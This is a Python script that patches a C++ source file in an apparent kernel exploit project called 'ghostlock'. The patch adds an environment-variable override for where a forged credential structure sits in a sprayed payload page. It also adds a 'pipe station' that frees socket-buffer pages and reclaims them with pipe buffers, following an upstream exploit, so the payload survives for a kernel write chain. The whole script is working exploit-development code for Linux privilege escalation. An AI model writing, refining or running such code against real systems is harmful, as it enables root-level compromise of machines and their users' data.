"""Two experiment knobs:
  GLK_CRED_PAGE_OFF=<hex>  place the forged cred at another offset in the page
  GLK_PIPE_STATION=1       free the skb pages and immediately re-own them with
                           pipes (the order the upstream exploit uses), so the
                           page keeps our bytes and stays alive for the chain.
"""
import io

P = r"ghostlock-app\src\core\support\util.cpp"
src = io.open(P, encoding="utf-8").read()

# --- 1. credential copy offset override -------------------------------------
OLD_CO = """                const size_t co = tcp_layout ? kernel::TCP_CRED_COPY_OFF
                                             : kernel::CRED_COPY_OFF;
                for (size_t i = 0; i < 0x100; i++) p[co + i] = 0;"""
NEW_CO = """                size_t co = tcp_layout ? kernel::TCP_CRED_COPY_OFF
                                       : kernel::CRED_COPY_OFF;
                /* GLK_CRED_PAGE_OFF moves the forged cred inside the payload
                 * page.  With a pipe holding only the first 4 KiB, every field
                 * the test touches has to live there, so the offset must be
                 * selectable. */
                {
                    const char *co_env = std::getenv("GLK_CRED_PAGE_OFF");
                    if (co_env != nullptr && *co_env != '\\0')
                        co = static_cast<size_t>(std::strtoull(co_env, nullptr, 16));
                }
                for (size_t i = 0; i < 0x100; i++) p[co + i] = 0;"""
assert OLD_CO in src, "cred offset anchor missing"
src = src.replace(OLD_CO, NEW_CO, 1)

# --- 2. pipe station --------------------------------------------------------
ANCHOR = """        pr_info("[spray] payload ready +%lldms\\n", ms_since(&t_spray));
        snitch.reset();
"""
assert ANCHOR in src, "payload-ready anchor missing"

PIPE = """        /* GLK_PIPE_STATION: the skb only borrows the page; as soon as the
         * socket is closed the page goes back to the allocator and anything can
         * take it.  Upstream frees the skb and immediately re-owns the page with
         * pipe_buffer objects, so the page keeps our bytes and cannot be stolen
         * while the write chain runs.  The pipe's page is what base names. */
        if (std::getenv("GLK_PIPE_STATION") != nullptr) {
            close_reclaim_sockets();
            const char *cnt_env = std::getenv("GLK_PIPE_COUNT");
            const size_t pipe_count =
                    (cnt_env != nullptr && *cnt_env != '\\0')
                            ? static_cast<size_t>(std::strtoul(cnt_env, nullptr, 10))
                            : 8UL;
            size_t taken = 0;
            for (size_t i = 0; i < pipe_count && i < g_pipe_fds.size(); i++) {
                if (pipe(g_pipe_fds[i].data()) != 0) break;
                const ssize_t put =
                        write(g_pipe_fds[i][1], skb_buf(), kernel::PAGE_SIZE);
                if (put > 0) taken++;
            }
            pr_info("pipe station: %zu/%zu pages taken\\n", taken, pipe_count);
        }
        pr_info("[spray] payload ready +%lldms\\n", ms_since(&t_spray));
        snitch.reset();
"""
src = src.replace(ANCHOR, PIPE, 1)

# --- 3. storage for the pipe ends ------------------------------------------
ANCHOR2 = "    static uint32_t g_witness_futex;\n"
assert ANCHOR2 in src, "witness anchor missing"
src = src.replace(
    ANCHOR2,
    "    static uint32_t g_witness_futex;\n"
    "    /* GLK_PIPE_STATION keeps its ends open on purpose: the page stays alive\n"
    "     * only while a pipe references it. */\n"
    "    static std::array<std::array<int32_t, 2>, 32> g_pipe_fds{};\n",
    1)

io.open(P, "w", encoding="utf-8", newline="\n").write(src)
print("patched", len(src))
